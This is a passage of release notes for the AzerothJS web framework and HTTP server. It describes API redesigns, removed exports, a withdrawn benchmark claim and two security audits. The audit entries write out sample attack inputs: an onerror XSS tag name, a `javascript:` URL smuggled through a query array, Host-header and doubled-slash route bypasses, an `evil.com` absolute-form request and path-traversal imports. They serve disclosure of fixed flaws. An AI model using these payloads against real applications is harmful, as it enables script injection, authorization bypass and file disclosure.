  read `undefined`), and a row variable inside a template literal stringified the
  getter's function body into the page. The param is now captured on the pass-through
  path too (`renderParamSpan`, the same reading `rowItemNames` does), so `item={ item }`
  emits `item()` and stays live per row.

- **A `<For>` EMBEDDED in a component prop expression keeps the row rewrite.** Markup
  inside a prop value (`fallback={ <ul><For ...>...</For></ul> }`) compiles in raw mode:
  the single reactive rewrite is deferred to the enclosing pass, which walks plain
  lowered text and had no IR to learn a row param from - so `row.label` inside such a
  For stayed a value read of the getter object. The row-param knowledge now crosses the
  text boundary the way nested keywords already do: the raw emission wraps the render
  arrow in a reserved `__azRow(...)` marker (the `__azMemo`/`__azSignal` pattern), the
  walk scopes the wrapped arrow's params as row items - innermost-first, so an interposed
  local of the same name still wins - and the rewrite strips the wrapper. Markers never
  reach emitted code.

  Recognition deliberately rides the marker and NEVER the `For` name: the runtime `For`
  is public manual API, and a hand-written `For({ children: (item) => ... })` callback
  receives getters the author already calls - a name-based rewrite would turn that
  legitimate `item()` into `item()()`. A negative spec pins the manual call untouched. The two mechanisms cannot double-fire on one occurrence: both
  are chosen by the same raw-mode flag at the single children-emission site - immediate
  IR rewrite when not raw, marker when raw.

  Both bugs were found building a production-shaped application (a market UI whose cards
  are component-rooted rows) and are pinned by codegen specs: component-rooted row,
  embedded For (marker-free output), nested For composing both mechanisms, and the
  hand-written `For({...})` negative.

### Fixed (http router + api) - found by the migration acceptance

- **A route segment declaring two parameters now fails registration loudly.** `:base...:head`
  (compound compare syntax) registered as ONE param named the whole text, so neither `base` nor
  `head` ever existed and every request could only 404 - found sitting silently broken in a real
  application. The boot error names both ways out (separate segments, or one param parsed in
  the handler). A single param with a compound VALUE (`/compare/:range` split on `...`) keeps
  the one-segment URL and actually works.

- **`HandlerContext` carries `path`.** The router-matched path was on the runtime object all
  along (a handler receives the SAME context a guard does) but the type hid it, forcing a cast
  the moment a handler passed its context to any `RequestContext`-typed helper.

### Fixed (azerothjs stream) - wire compatibility

- **The SSE parser now reassembles multi-line payloads correctly, and stops eating leading
  spaces.** A new weld spec pipes the server framer's output through
  `createStream({ parse: 'sse' })` - both public surfaces, `fetch` swapped for `app.handle` -
  and its FIRST run caught a real incompatibility: the framer splits a multi-line payload into
  multiple `data:` lines per the SSE grammar, and the parser joined them back WITHOUT the
  newline. Per the WHATWG spec (and EventSource), data lines in one event join with a single
  LF - they do now. The parser also stripped ALL leading whitespace after `data:` where the
  spec strips at most one space; a token stream whose separators ride as leading spaces was
  silently reflowed. Payloads now round-trip byte-exact, and the weld spec pins it.

### Changed (http api) - BREAKING

- **The contract trio is ONE concept now: `feature()`.** `defineContract` + `implement` +
  `mountApi` (plus the guards map, `only()`, `group`, `merge`, `route` and the six standalone
  verb helpers) are replaced by a single colocated declaration:

  ```ts
  export const api = {
      keys: feature('/keys', [requireAuth], (routes) => ({
          list:   routes.get('/', { output: keyList }, (context) => listKeys(context.accountId)),
          create: routes.post('/', { input: keyInput, output: keyRecord }, (context) => mint(context)),
          revoke: routes.del('/:keyId', {}, (context) => revoke(context.params.keyId))
      }))
  };
  register(app, api);
  ```

  The decision was measured, not aesthetic: building the same product both ways, colocation
  halved the files and the imported symbols, wrote each route's name once instead of three
  times, and collapsed seven concepts to three. What each deleted concept turned out to be:
  `defineContract` was key-assertion then `return shape`; `implement` was a type device that
  could not express per-route guards; the guards map was the third place a route's name was
  written and the source of two recorded defects; only `mountApi` did real work, and it
  survives as `register` - including the schema-failure -> 422 flat-field-map conversion and
  the ~standard sniffing that keeps zod/valibot/arktype boundaries a 422 rather than a 500.

  Guards move to where they read best: the feature chain covers every route; `routes.with(...)`
  REPLACES the chain for one declaration (nearest wins - what `only()` did, now visible at the
  route); `routes.with()` is the deliberate unguarded opt-out. Additions still flow typed into
  handler contexts, maybe-returning guards still type Partial, and interface-typed additions
  still survive - the proven inference machinery carried over.

  **Four route kinds are first-class**: `routes.form` (multipart with validated fields and caps),
  `routes.raw` (webhooks over raw bytes, downloads, `conditional()` 304s), and `routes.stream` (SSE)
  declare beside the JSON verbs, inherit the feature guard, and appear in the manifest and the
  OpenAPI document. Under the old contract these four were hand-mounted around the system,
  re-implemented their own authorization, and were invisible to the spec - the measured build's
  OpenAPI described 12 of its 16 routes and silently omitted the webhook and the stream.

  **The client is typed from `typeof` plus a manifest, not a runtime contract value.** The old
  design's justification - "types erase, so the client needs the contract value" - conflated
  "a type is not enough" with "a type plus two runtime fields per route is not enough".
  `manifestOf(features)` projects method + path per route (a few hundred bytes, no schemas, no
  functions) from the same declaration the server registered; `createClient<typeof api>` infers
  everything else. A browser bundle now imports server TYPES only - a feature holds handlers,
  and handlers hold your database.

  **Withdrawn, deliberately**: client-side pre-validation. The schemas no longer travel to the
  browser, so a bad input is caught at the server boundary (same 422, same `ApiError.fields`
  map into the form's `setError`) instead of before the wire. Input validation lives where
  input originates: `createForm({ schema })` already validates the form with the same schema -
  which is where it actually happened in real applications. Nothing fails to compile from this
  change; the behavior moves one hop. `ClientOptions.validateResponses` is gone with it.

  The old key-space failure (`implement` keying relative while `mountApi` keyed from the root -
  it compiled and failed at boot, with a diagnostic error explaining the split) is structurally
  impossible now: one set of names keys the routes object, the manifest, the client surface,
  and the installed endpoints. The spec that pinned the diagnosis now pins the impossibility.

### Removed - BREAKING

- **Four exports that were one-liners over another export.** Each did nothing its target could not,
  and each was a second name a reader had to learn, choose between, and hover to tell apart:

  - `toFetchHandler(app)` was `app.handle.bind(app)`. Its whole module is gone.
  - `acceptQuery(types)` was `{ 'accept-query': types.join(', ') }`.
  - `queryResult(data, opts)` was `json(data, { headers })` with three optional headers moved from
    the object literal into named options. QUERY routing itself is untouched - `app.query` and the
    contract's `query()` still exist; only the response sugar went.
  - `jsonSink` duplicated `@azerothjs/logger`'s `ndjsonSink` under a different name in a package
    that ships alongside it. It had no importer anywhere. The function survives as the kernel
    logger's private default, which is the only thing it was ever used for.

- **`@azerothjs/language-server/language-service` publishes 18 symbols instead of 70.** The entry
  exported the whole pipeline - `classifyPosition`, `collectMarkupNodes`, `LineIndex`, `StyleIndex`,
  `BUILTIN_COMPONENT_MAP`, `DOM_EVENTS`, `Metrics`, `containedPath`, `isVirtualFile`,
  `toAzerothPath`, and some thirty LSP protocol types - alongside the facade that uses them.

  Measured across every file in the repo and the editors that import this subpath, exactly 17 of
  those 70 were ever imported through it, and only five reach another package: `AzerothProject` and
  `toVirtualFile` (the ESLint parser), `generateVirtualCode`, `CodeMapping` and `containedSibling`
  (the TypeScript plugin). What remains is the facade, the options its methods take, the constants
  an editor echoes in its capabilities, and those five. The stages are how the service is BUILT,
  not how it is used; one that proves useful outside can be published on that evidence.

- **A dead completion-source plugin API in the language server.** `registerCompletionSource`,
  `clearCompletionSources` and the `CompletionSource` type were an extension point with no way to
  reach it: nothing in the repo, the editors, the templates or the docs ever registered a source, so
  the loop consuming the registry could never have a member. The internal fan-out that walked it went
  with them.

- **`setMetricsEnabled` and `getMetrics` module aliases**, which re-exported `perf.setEnabled` and
  `perf.snapshot` under names the language service already had as real methods. Two ways to reach one
  thing, one of them unreachable in practice; the class methods are unchanged.

- **`@azerothjs/eslint-plugin`'s named `rules` export.** The default export IS the plugin and carries
  `rules` on it. Every consumer, all three shipped templates included, imports the default.

- **`prettySink` from `@azerothjs/http`.** `@azerothjs/logger` exports a `prettySink` too, and the
  two were incompatible: that one is a FACTORY returning a sink, this one WAS a sink. Both packages
  appear in the same server file, so `createMinimalLogger({ sink: prettySink })` was correct with one
  import and silently installed a factory as the sink with the other.

  The justification for a private copy - that the kernel is zero-dependency - was not true:
  `@azerothjs/http` already declares `@azerothjs/logger` as a dependency and imports `printBanner`
  from it. The sink had no consumer beyond its own test, so it is gone rather than renamed. Reach for
  `@azerothjs/logger` when you want pretty output; `createMinimalLogger` keeps its private default.

- **The co-range placement machinery no longer ships on the `azerothjs` root.** `createCoMarkers`,
  `appendToCo`, `clearCo`, `adoptCoRange`, `resolveMountNode` and the `CoTarget` type are the
  comment-marker infrastructure the renderer's control-flow components build on. Their own barrel
  says outright "framework infrastructure consumed by the renderer, not app-facing API", but the
  root entry star-exported that barrel, so all six sat in application autocomplete beside
  `createSignal`. Nothing outside the package imports any of them; the root now names what it
  takes from the component layer (`destroyComponent`, `ErrorBoundary`). Compiled `.azeroth` output
  is unaffected - generated code imports from `azerothjs/internal`, which never carried them.

- **`playTransitionClasses` left the renderer barrel.** Its export comment claimed generated
  `.azeroth` output imports it; the compiler emits no such import - generated modules pull from
  `azerothjs/internal`, whose export list never had it. Its one caller is the router's route
  transition, inside the package. `<Transition>`, `<TransitionGroup>` and `Routes` transitions are
  untouched.

- **`@azerothjs/devtools` publishes `installDevtools`, not the parts it is assembled from.**
  `createAgent`, `previewValue` and `detectLeakTrend` are how the panel is built; every consumer of
  the three lives inside the package and imports the defining module directly. The agent's types
  stay exported, because the surviving surface references them.

### Fixed (http responses)

- **`redirect`, `noContent` and the bodyless arm of `created` can carry a `Set-Cookie`, and take the
  adapter's fast path.** All three built a plain `Response` instead of going through the kernel's
  response constructor, with two consequences.

  `redirect` had no `init` parameter at all, so a `Set-Cookie` could not be attached to a redirect
  in any way. Sign-out is "expire the session cookie AND redirect": a logout that redirects without
  clearing the cookie leaves the user signed in. `redirect(location, status, init)` now takes
  headers, and every cookie survives - header iteration collapses duplicate `Set-Cookie`, so a
  session and a CSRF cookie both reaching the socket depends on the `getSetCookie()` path the kernel
  response already implements.

  All three also lost the `PayloadResponse` fast path (`writeHead` + `end`, no web-stream), which
  made the two most common bodyless replies the slowest ones to write. A 204 still declares no
  `Content-Length` and no body, per RFC 9112 section 6.2.

### Fixed (http contract)

- **`query()` can declare a query-string schema, like every other verb.** Its definition type omitted
  the `query` field the five other helpers carried, so a QUERY route declared through `query()` could
  not describe its query string while the identical route declared through `route({ method: 'QUERY' })`
  could. The six verb helpers were six independent copies of one object literal, which is how the
  drift went unnoticed; they now delegate to `route()`, so a route object is built in exactly one
  place. The doc claiming they already did this - "the same relationship `app.route` has to
  `app.get`" - was aspirational: `App.get` does delegate, these did not.

### Changed (azerothjs dev/prod separation) - BREAKING

- **The devtools bridge moved off the root entry to `azerothjs/internal`.** `setDevtoolsHook`,
  `snapshotReactiveGraph`, `peekNode`, `pokeNode`, `DEVTOOLS_PROTOCOL_VERSION` and their eight
  types are framework infrastructure with exactly one consumer (`@azerothjs/devtools`, updated),
  and `pokeNode` writes arbitrary values into any registered signal - none of it belongs in
  application autocomplete. Import from `azerothjs/internal` if you are building an agent.

- **One `DEV` gate, honestly documented.** The runtime's dev checks now flow through a single
  module-level constant (computed once off `globalThis`), replacing three per-call probes - and
  the comment claiming the check "folds away in a production build" is corrected: a bundler's
  `define` of `process.env.NODE_ENV` matches the bare token, never a `globalThis` probe, so this
  is a runtime behavior switch, stated as such.

  Five advisory warnings that previously shipped ungated now run only in dev: the `<For>`
  duplicate-key warning, the nested-island and no-loader island warnings, the router search-schema
  degradation warning, and the transition `display: contents` probe - the last one also stops
  calling `getComputedStyle` on EVERY transition start in production, a per-animation cost that
  bought nothing outside dev.

  Two sites deliberately stay in production, upgraded to `console.error`: an island that throws
  while reviving and a route guard that throws (navigation vetoed). Both swallow an exception by
  design - graceful degradation - and a production incident with zero signal is worse than one
  log line.

### Changed (azerothjs renderer) - BREAKING

- **`<For>` hands the row builder GETTERS: `children: (item: () => T, index: () => number)`.** Under
  the by-value form, a row whose key survived while its item was REPLACED - the immutable-update
  pattern every store produces - kept rendering the values it was built from. The store was right,
  the screen was wrong, and nothing was logged. Two applications hit this independently, the second
  AFTER the trap was documented; it was the single highest-frequency defect found building real
  products on this framework. A dev warning shipped in 1.2; this is the fix. A replaced item now
  updates its row's live bindings in place - same element, no rebuild - verified in a real browser.

  `.azeroth` markup does not change: a row body still reads `item.name`, and the compiler emits the
  getter call (`item().name`), the same value-read idiom `state` and `form` fields already follow.
  The index param joins the same rule. Manual TypeScript callers add the calls: `item.name` becomes
  `item().name` in row builders; `key` still receives the value. The stale-row dev warning and the
  per-row item retention that powered it are DELETED - the trap they watched for is structurally
  impossible now.

  `VirtualList.children` moves in lockstep - and the getter contract fixed a latent bug of its own:
  a reused row's absolute `top` position was a static string, so an insertion above a visible row
  left it misplaced until a scroll. The position binding is reactive now.

### Changed (azerothjs SSR) - BREAKING

- **`renderToStaticMarkup` is gone; `renderToString` takes `{ markers }`.** They were the same
  private function called with `true` and `false`. Two names for one boolean is a choice a reader
  can get wrong in both directions - marker-laden HTML into an email, or marker-free HTML into a
  page that then fails to hydrate - and nothing but the name distinguished them at the call site.

  `renderToStaticMarkup(c)` becomes `renderToString(c, { markers: false })`. The capability is
  unchanged; `renderToDocument`'s `static` option still selects between them.


### Fixed (renderer events)

- **`event.currentTarget` in a compiled component is the element again, not the document.**
  Markup handlers lower to `bindEvent`, which routes bubbling types through one document-level
  listener. The browser sets `currentTarget` to the node whose listener is running - the document -
  and the dispatcher fixed up `this` but never `currentTarget`. Since markup handlers are arrow
  functions, and arrows have no `this`, `currentTarget` is the only way a handler can reach its own
  element, so every one of them received the wrong node.

  It failed loudly on methods the document lacks (`event.currentTarget.setPointerCapture(...)`, the
  standard way to make a drag survive the pointer leaving the element) and silently wherever the
  document happens to have the property, which is the worse half. `h()` was never affected - it
  attaches per-element listeners - so the two render paths disagreed, and a test written with `h()`
  cannot observe the bug. The regression test drives `bindEvent` for that reason.

  `currentTarget` is now defined for the duration of each handler call and the original descriptor
  restored afterwards, so a document-level listener registered by application code still observes
  the document.

### Fixed (control flow)

- **A keyed `<For>` warns in development when a reused row's data went stale.** A row is built once
  from the item it was handed and is not rebuilt while its key is unchanged. A list keyed by id
  whose rows display mutable fields therefore renders the values those fields held when the row
  first appeared, and never updates them - the store is right, the screen is wrong, and nothing is
  logged.

  The reconciliation itself is correct and unchanged; the trap is that reading a field off the item
  the row builder handed you is the natural way to write a row. The warning names the field that
  went stale and both remedies: fold the changing field into the key, or pass a getter and read it
  through a `derived`. It is development-only and folds away in a production build.

### Added (http)

- **`conditional()`, `etagFor()` and `matchesEtag()` - conditional JSON responses.** A polled
  endpoint is the most common thing an API serves and the most wasteful to serve unconditionally.
  These turn "nothing changed" into a bodyless 304, handling comma-separated `If-None-Match` lists,
  `W/` weak validators and `*`.

  `scope` is a REQUIRED option rather than an optional one. An entity-tag computed over the body
  alone means two callers whose rows happen to serialize identically share a validator, and handing
  one of them a 304 serves the other's data out of its cache. Naming what the response varies by
  turns a silent cross-tenant leak into a parameter that cannot be forgotten.

  The existing `matchesEntity` in static file serving is unchanged and stays private: it is
  specialized for files, understanding encoding-suffixed validators and `If-Modified-Since` dates.

### Fixed (logger sinks)

- **A stream handed where the options object belongs now throws instead of writing to stdout.**
  `prettySink` and `ndjsonSink` take `{ stream }`, so a bare stream became the options bag,
  `options.stream` read undefined, and the sink fell back to stdout - leaving the configured file
  empty and every line on the console, with nothing naming the cause. In production that reads as
  "logging is broken" while the evidence of the misconfiguration is the first thing lost.

  TypeScript already rejected the call (a writable has no properties in common with the options
  type), so this is the guard for a JavaScript caller. `prettySink()`, `prettySink({})` and
  `prettySink({ stream })` are unchanged.

### Fixed (contract mount diagnostics)

- **A group-relative handler map mounted against the whole contract now names the mistake.**
  `implement(routes, ...)` keys its result relative to the routes it was passed - the only key
  space a feature file can know - while `mountApi(app, contract, ...)` keys from the contract root.
  Spreading the first into the second compiles and fails at boot, and the old error reported a
  generic "route has no handler", leaving the reader to work out that the two halves of one feature
  count from different places.

  The mount now checks whether the BARE key is present, which is exactly this mismatch and nothing
  else, and says so - naming both ways out, including the `mountApi(app, contract.<group>, ...)`
  call that fixes it. A genuinely missing handler still reports plainly, with no misleading hint.

  Found by building a realistic multi-feature application rather than a demo: the mismatch does not
  appear until a contract has more than one group, which is why no existing project surfaced it.
  The underlying design - two key spaces for one feature - is not addressed here.

### Changed (contract client)

- **The typed client now reports every failure as `ApiError`.** It validates input locally before
  sending - deliberately, since that failure costs no network - but threw `SchemaError` for the
  local case and `ApiError` for a server refusal. One logical failure ("validation failed")
  arrived as two types with different shapes, and only the server one carried `status`/`code`.

  That is why a real application accumulates a dozen copies of
  `err instanceof Error && err.message !== '' ? err.message : 'fallback'`: `instanceof ApiError`
  genuinely does not catch client-side validation, so reaching for the typed error does not work
  and duck-typing is the rational response. **The typed error was unreachable in the exact case it
  was designed for**, which was only visible once a realistic application was built against it.

  Local validation now reports `status: 422` and `code: 'validation-failed'` - the same pair the
  server sends for the same failure - and keeps the form-ready `fields` map that made
  `SchemaError` worth catching. A caller cannot tell where the failure was caught, and no longer
  needs to. **BREAKING** for anyone catching `SchemaError` from a client call; catch `ApiError`.

### Fixed (logger, compiler, public types)

- **A logger name containing a regex character deleted other writers' files.** Folder-mode
  retention interpolated the configured `name` straight into the pattern that decides what
  `unlinkSync` removes, so the name acted as a pattern rather than a literal: `[a-c]` matched
  `a-`, `b-` and `c-`, and the likelier `api.v2` matched `apiXv2`. Reproduced - a sink named
  `[a-c]` pruned two files belonging to unrelated services sharing the directory. Not remotely
  exploitable, since `name` is developer configuration and never request data, but escaping an
  interpolated value costs one call and a name should select its own files and nothing else.

- **Five types were public in effect but not nameable.** Each appears in an exported signature or
  union while the package entry never re-exported it, so a consumer could call the function but
  not write down its parameter or narrow its result: `RouteDecodeError` and
  `StreamMultipartOptions` from `@azerothjs/http`, and `TypeCheckOptions`, `MarkupOutput` and
  `OpaqueStatements` from `@azerothjs/compiler`. `RouteDecodeError` is the member added to
  `RouteResult` earlier in this release, so nobody could narrow the union it joined.

- **The compiler's attribute escaper now matches the runtime's.** It escaped `&` and `"` where the
  runtime escapes `&`, `"`, `<` and `>`. Both are safe inside a quoted value and the compiler's
  only ever sees author-written static markup - but two functions with one name and different
  escape sets is a trap for whoever first routes dynamic content through the wrong one.

### Corrected (performance claims)

- **The "ahead of Fastify on the five-scenario geometric mean (~4%)" claim in [0.9.0-beta.1] does
  not hold and is withdrawn.** Re-measured with the same stated methodology (autocannon, 100
  connections, interleaved same-machine A/B, 3 runs x 8s), `@azerothjs/http` is **~5% behind**
  Fastify on that geomean, reproducibly: -5.5%, -4.1% and -6.2% across three runs, and -4.2% at 50
  connections. The measurement used a rebuilt interleaved A/B harness linked to the local packages,
  persisting a JSON artifact per run (Node version, platform, settings, per-scenario medians and
  every individual run). The original harness sat in an untracked sibling directory and wrote
  nothing at all, so the number outlived its evidence - which is why this went unnoticed for three
  minor versions, and why any future claim needs a stored artifact behind it.

  Three findings that should not be collapsed into each other:

  - **The security work accounts for part of the gap, not all of it.** The same benchmark against
    `8bf1c71` (before both audits) gives ~-2%, so the two security commits cost roughly 3 points.
    The pre-audit code was already behind, so the fixes did not turn a lead into a deficit.
  - **The original claim was measured against 0.8.0-beta.2**, whose handler signature no longer
    exists: its server entry used the two-argument `(request, ctx)` form and imported `serve` from
    the package root. That entry cannot run on 1.1.0 at all, so the old numbers describe a
    materially different framework and were never re-earned across the 1.0 API change.
  - **Run duration changes the sign.** At 2 seconds the same comparison reports azerothjs ~4%
    ahead; at 8 seconds it reports ~5% behind, because a short run never reaches steady state. The
    published figure is close to what a too-short run produces.

  Still unverified against 1.1.0 and NOT re-measured here: the Express/Koa/Nest comparisons in the
  same entry. The js-framework-benchmark and `ws` claims were checked against their stored raw data
  and do hold - but for 0.8.0-beta.2, not for the current release.

- **Measured cost of the security work on the paths it touched.** Three commits compared in one
  process, interleaved, 21 rounds, medians with interquartile bands: SSR render **-8% to -13%**
  (real - the renderer safety gate is the XSS defence that caught two criticals, so the cost is
  accepted, and now documented rather than assumed); HTTP dispatch **-4% to -7%** (borderline, the
  verdict moved between runs); WebSocket frame parsing **+77% to +82%** (a real improvement, from
  the first audit's parser rewrite).

### Security (second adversarial pass: fuzzing, differential testing, editor tooling)

A second audit attacked the framework by RUNNING it rather than reading it: 16 million seeded
fuzz cases against invariance oracles, and behavioural comparison against React, Express,
Fastify, Hono and Koa on identical input. It also opened the packages the first pass never did.
Two things stand out. The fixes from the first pass were themselves the largest unreviewed
surface, and the renderer's safety gate - written in that pass - had the two worst holes found
here. And where a guarantee was judged by a value's declared TYPE rather than by the bytes that
actually get written, the gate could be walked around.

- **Any prop carrying a `javascript:` URL rendered live unless it was a string.** `assertSafeUrl`
  tested `typeof candidate === 'string'`, while both writers end in `String(value)`. A
  one-element array, a `String` object, or anything with a `toString` walked past every URL
  attribute - `href`, `src`, `action`, `formaction`, `poster`, `data`, `xlink:href`. An array is
  the realistic carrier: `?next=javascript:alert(1)&next=x` yields one from every mainstream
  query parser. The string form threw, so the policy was never in doubt, only its reach. The gate
  now judges the coerced value. React neutralizes the same input; AzerothJS was the looser of the
  two, which is what made it a defect rather than a difference.

- **Tag names were never validated, only checked against a refused-name set.** `serializeElement`
  interpolates the name straight into `<...>`, so `h('img src=x onerror=alert(1)', {})` emitted
  that verbatim and the browser parsed the attributes back out. Confirmed executing in Chromium.
  `document.createElement` rejects the same name, so the DOM path failed safe and only SSR
  injected - precisely the server/client split the gate exists to prevent. Tag names now have to
  be tag names, including through `unsafeTag()`, which authorizes a refused TAG and was never
  meant to authorize arbitrary markup.

- **An `on*` prop was skipped case-sensitively but gated case-insensitively.** `ONCLICK` or
  `OnClick` carrying a real handler missed the skip, so the renderer CALLED it to see what it
  returned - running a click handler on the server, once per render - and then reported that an
  `on*` prop must be a function, which it was.

- **`//admin` reached the `/admin` handler.** The router dropped every empty path segment, so
  `//admin`, `/admin//panel` and `/admin/panel//` all resolved to the protected route.
  Differential testing put AzerothJS alone in this: Express, Fastify, Hono and Koa all 404, and
  RFC 3986 6.2.2 does not list empty-segment removal among the normalizations that preserve
  equivalence. Being the permissive outlier is what made it exploitable, in two directions: a
  proxy or WAF rule keyed on `^/admin` does not match `//admin` and forwards it, and an in-app
  guard on `context.url.pathname` - the standard accessor, not the framework-specific
  `context.path` - sees a string that fails `startsWith('/admin')` while the handler still runs.
  Empty segments are no longer collapsed. Trailing-slash equivalence is unchanged; it cannot
  shift a prefix. **This is a breaking routing change**: a client that spells a path with a
  doubled slash now gets a 404.

- **An absolute-form request target was concatenated onto our own authority.**
  `GET http://evil.com/admin HTTP/1.1` became `http://thttp://evil.com/admin`, whose path is
  `//evil.com/admin` and whose host is a fabricated `thttp`. RFC 9112 3.2.2 requires a server to
  accept absolute-form and 3.3 says the target IS the request-target. Three consequences, all
  live: the request routed to the wrong resource, `request.url` was not a legal URL, and
  `context.url.host` reported an authority no client sent, so a host check written on it compared
  against garbage. The path is now taken from the target; the authority deliberately is not,
  because letting the request line choose the origin is worse than the bug.

- **`App.handle` could resolve with something that is not a Response.** Its docblock promises
  that it "cannot throw and cannot reject; every failure becomes an error Response", and its
  signature says `Promise<Response>`. The throw path honoured that; the return path did not. An
  async handler that forgets to `return` on one branch resolved the request with `undefined` -
  the most common handler mistake there is. Nothing rejected, so `onError` never fired and an
  observer recorded a success.

- **The editor tooling had no path containment at all.** A `.azeroth` file in a repository
  someone cloned is untrusted input, and both module resolvers handed
  `path.resolve(dirname(importer), specifier)` straight to the filesystem, with no containment
  check of any kind (the specifier test also admits a root-relative `/...`, which resolves outside
  the workspace; a Windows drive-letter path was never admitted, so `..` is the escape that
  matters). `import x from '../../../../secret.azeroth'` was resolved,
  read, compiled, and its string literals rendered into a hover tooltip; `document-links` probed
  arbitrary paths with `fileExists` and emitted a link only when one existed, which is an
  existence oracle with a clickable `file://` target. The check that was missing is the one
  `@azerothjs/http`'s static handler already applies to a request path, and it is now shared:
  containment on the resolved path, then on what the filesystem really resolved, so an in-tree
  symlink cannot point out of the tree.

- **A 405 advertised an `Allow` set missing a method the server answers.** The router serves HEAD
  off a GET registration, but the set was built from raw handler keys, which never contain HEAD.
  RFC 9110 10.2.1 defines `Allow` as the methods the resource supports; clients act on it.

- **A render could be driven into unbounded recursion from data.** `resolveThunks` bounds its
  unwrap specifically to survive a getter that returns a getter forever, and at the bound returns
  the value still as a function - whereupon `serializeChild` called itself on it, landed back in
  the same branch, and resolved to a function again. The cap was real; its caller undid it. The
  child-array branch had no bound of its own, so an array containing itself did the same. Both
  came out of the render entry point as an uncaught `RangeError`, killing the request.

- **A malformed percent-escape answered 404 where the router's own comment promised 400.** A `%`
  not followed by two hex digits is not a valid URI (RFC 3986 2.1), so the target is malformed
  rather than unknown, and RFC 9110 15.5.1 makes that a 400 - which Express and Fastify both
  return. The router reported it as a routing miss and the app layer turned every miss into a
  404. `RouteResult` gains a `decode-error` kind, which is what the comment described all along.

- **Editor projects and caches grew without bound.** One `ts.LanguageService`, program and lib
  set materializes per nearest-tsconfig directory touched - roughly 48 MB resident each - and the
  only eviction was workspace-folder REMOVAL, which a session never performs. Browsing a
  repository with a few dozen package directories drove the extension host past a gigabyte. The
  same shape existed with no eviction at all in the ESLint project pool and the tsserver plugin's
  compiled-file cache. All three are now bounded, least-recently-used first.

- **`tsconfig.json` discovery walked to the filesystem root.** A config placed ABOVE the folder
  the editor opened was found and obeyed, and a tsconfig is not inert: `files`/`include` pull
  arbitrary `.ts` into the program - whose contents come back quoted verbatim in type errors -
  and `paths` redirects module resolution, so go-to-definition lands wherever the config chose.
  The walk now stops at the opened workspace folder, which is the line Workspace Trust draws.

- **Which frames an application saw before a protocol violation depended on TCP segmentation.**
  `push()` accumulated frames in a local array and threw on reaching the bad one, so everything
  parsed earlier in that call was discarded with the array - while the same bytes arriving in
  separate segments had already been returned and delivered. The peer chooses the segmentation.
  Fuzzing put it at 6,204 of 50,000 cases. No capability is gained by an attacker, since they
  decide whether to send the malformed frame at all, so this is a determinism defect rather than
  an exploit - but it contradicted the rule `socket.ts` already states for `[close][text]`:
  everything up to the terminating event is delivered, nothing after. A frame that completed
  before the violation arrived while the connection was healthy, and is now delivered either way.
  `ProtocolError` carries them on a new `frames` field.

- **`<` and a backtick were missing from the invalid-attribute-name set.** Not exploitable alone -
  a spec tokenizer keeps `a<b` as a single attribute name - but the name is written straight into
  the tag, and a serializer interpolating attacker text should not be the thing deciding which
  delimiters happen not to matter today.

- **The language server's document gate ignored the URI scheme.** `uri.endsWith('.azeroth')`
  admitted `http://evil/x.azeroth`, which then keyed a language service on whatever the path
  conversion made of it. `uriToPath` also applied a single `decodeURIComponent` with no
  normalization afterwards, so `%2e%2e` reached the filesystem as a live `..` - the one point in
  the pipeline where an encoded traversal is visible as one. Both are closed.

### Fixed (templates)

- **Every scaffolded app was born failing its own `azeroth check`.** The shipped ESLint config
  sets `brace-style: allman` and also pulls in `js/recommended`, which carries
  `no-unexpected-multiline` - and Allman puts a multi-line call's opening paren on its own line,
  which that rule reads as two statements. The two cannot both hold. The fullstack template's own
  `createRouter` call tripped it, so `npm run check` failed on a freshly created project before a
  line of user code existed. There is no ASI hazard in the pattern (a parenthesis there can only
  continue the call), so the rule is off and the house style stands. The monorepo's own config had
  the same latent conflict and got the same treatment. Only booting a scaffolded app surfaces
  this: the monorepo's linter ignores `templates/`, and the template specs are not collected by
  the monorepo's test runner.

### Security (http kernel)

An adversarial audit across every package reproduced each of the following against real sockets
and real browsers. The pattern worth naming, because it explains all of them: the kernel's
guarantees held exactly as documented, and nothing OUTSIDE the kernel re-established them.

- **The routed path was built from the client-controlled `Host` header.** `AdapterRequest.url`
  composed `${scheme}://${authority}${target}` from raw `headers.host`, of which only
  `X-Forwarded-Host` was ever validated, and the kernel recovers the path by scanning for the
  first `/` after `://`. A `/`, `?` or `#` inside `Host` therefore moved the authority/path
  boundary: `GET / HTTP/1.1` with `Host: h/admin` executed the `/admin` handler, and
  `GET /admin` with `Host: h?x` executed `/admin` while `context.url.pathname` reported `/`.
  Every layer that reasons about the path disagreed with the router - an ingress or WAF path
  rule saw `/`, an in-app prefix guard saw `/`, and the shipped request logger recorded `/` or,
  for a `Host` that would not parse at all, nothing. `Host` is now validated with the same
  grammar `X-Forwarded-Host` already used, falling back to `localhost`.

- **`context.path` is new, and it is the path to make policy decisions on.** The router matches
  decoded segments, so `/%61dmin` is the route `/admin` - while `url.pathname` preserves the
  client's spelling, so a prefix check written on it could be bypassed by re-spelling the path
  that still reached the protected handler. There was no canonical path available to compare
  against; now there is one. (An empty segment, `//admin`, was in that set when this landed and
  is no longer: see the entry above, which stops the router matching such a path at all.)

- **A single request could kill the process, through five reachable triggers.** `App.handle`
  cannot reject, but the layers around it could, and nothing caught them: the node adapter
  dispatched into a bare `.then()`, `pipeline()` had no error path at all, and no
  `unhandledRejection` handler existed anywhere in the framework, so Node's default policy
  (terminate) applied. Confirmed triggers: a CORS `origin` predicate throwing on the
  `Origin: null` that sandboxed iframes send by themselves; a rate-limit store rejecting, which
  the module's own docs invite by recommending Redis; `writeHead` throwing on an out-of-range
  status or a CRLF in an error header; and `errorResponse` itself throwing from inside
  `handle`'s catch on a `details` payload containing a BigInt or a cycle. `pipeline()` now
  terminates the error path the way `App.handle` does, and the adapter catches whatever still
  escapes, answering 500 before headers are sent and destroying the connection after.

- **The last-resort error path could no longer fail.** `encodeError` guards its own
  `JSON.stringify` and degrades to the envelope, `String(error)` is replaced by a stringifier
  safe for a thrown value with no primitive conversion, and an error's mandated headers are
  normalised through real `Headers` (which rejects CRLF and NUL) with the framing headers
  re-asserted last, so a supplied `content-length` can no longer declare a length the body does
  not have and desynchronise a keep-alive connection.

- **`dev:false` published `HttpError.details` on a 5xx while hiding the message.** `details` now
  follows the message rule: a 4xx still carries it (the 422 validation field map is the
  documented form contract and is unaffected), a 5xx does not. A DSN with credentials and the
  SQL that failed were previously returned to the client on a 500.

- **A response header written the standard way could be silently dropped in production.**
  `PayloadResponse.headers` materialises a detached view, and the adapter wrote only the raw
  record, so `response.headers.set('cache-control', 'no-store')` in middleware was reported by
  `app.handle()` - the entire documented testing story - and never reached the socket. A
  `Set-Cookie` added that way was dropped in production while the test asserting it passed.
